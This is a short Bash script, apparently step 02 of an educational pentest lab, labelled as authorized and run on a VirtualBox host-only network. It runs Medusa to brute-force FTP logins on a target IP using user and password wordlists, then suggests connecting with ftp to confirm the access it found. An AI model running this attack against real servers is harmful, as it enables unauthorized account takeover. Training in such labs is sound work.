#!/usr/bin/env bash
# 02 - Força bruta em FTP com Medusa
# Uso: ./02_bruteforce_ftp.sh [IP_DO_ALVO]
# Laboratório controlado e autorizado (VirtualBox host-only) — uso educacional.

set -euo pipefail
TARGET="${1:-192.168.56.101}"
USERS="$(dirname "$0")/../wordlists/usuarios.txt"
PASS="$(dirname "$0")/../wordlists/senhas.txt"

echo "[*] Medusa -> FTP em $TARGET"
medusa -h "$TARGET" -U "$USERS" -P "$PASS" -M ftp -t 6

echo
echo "[*] Validar o acesso encontrado:"
echo "    ftp $TARGET"
